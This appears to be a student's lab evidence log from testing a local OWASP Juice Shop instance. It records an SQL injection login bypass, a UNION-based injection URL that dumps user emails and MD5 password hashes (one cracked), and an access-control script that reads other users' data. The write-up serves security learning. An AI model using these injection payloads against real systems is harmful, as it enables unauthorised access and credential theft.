# Day 3 evidence (captured live against my local Juice Shop)

Date: 2026-12-01. Target: http://localhost:3000 on my laptop only.

## F-01 + F-05 — admin login via SQLi, then the admin page
I logged in with email `' OR 1=1--` and a junk password, and Juice Shop confirmed two challenges on its own:

- "You successfully solved a challenge: Login Admin (Log in with the administrator's user account.)"
- "You successfully solved a challenge: Admin Section (Access the administration section of the store.)"

The `#/administration` page then loaded with the full Registered Users list (24 users) and all customer feedback.
Screenshot: `day3-admin-login.jpg`.

## F-06 — UNION SQL injection in search (no login)
First try leaked the database type by reflecting the raw error:
`Error: SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns`

With the column count fixed to 10, the search returned the users table through the product search:

```
/rest/products/search?q=qwert')) UNION SELECT id,email,password,4,5,6,7,8,9,10 FROM Users--
```

Sample of the response (email in `name`, MD5 hash in `description`):

```
admin@juice-sh.op   0192023a7bbd73250516f069df18b500   (= md5 of "admin123")
jim@juice-sh.op     e541ca7ecf72b8d1286474fc613e5e45
bender@juice-sh.op  0c36e517e3fa95aabf1bbffc6744a4ef
```

The admin hash is the MD5 of `admin123`, so weak hashing turns a read-only leak into full account takeover.

## F-03 + F-04 — run the script
`./scripts/exploit-access-control.sh` registers a normal user and then lists every account
(`GET /api/Users`) and reads a basket that isn't mine (`GET /rest/basket/1`) with that non-admin token.
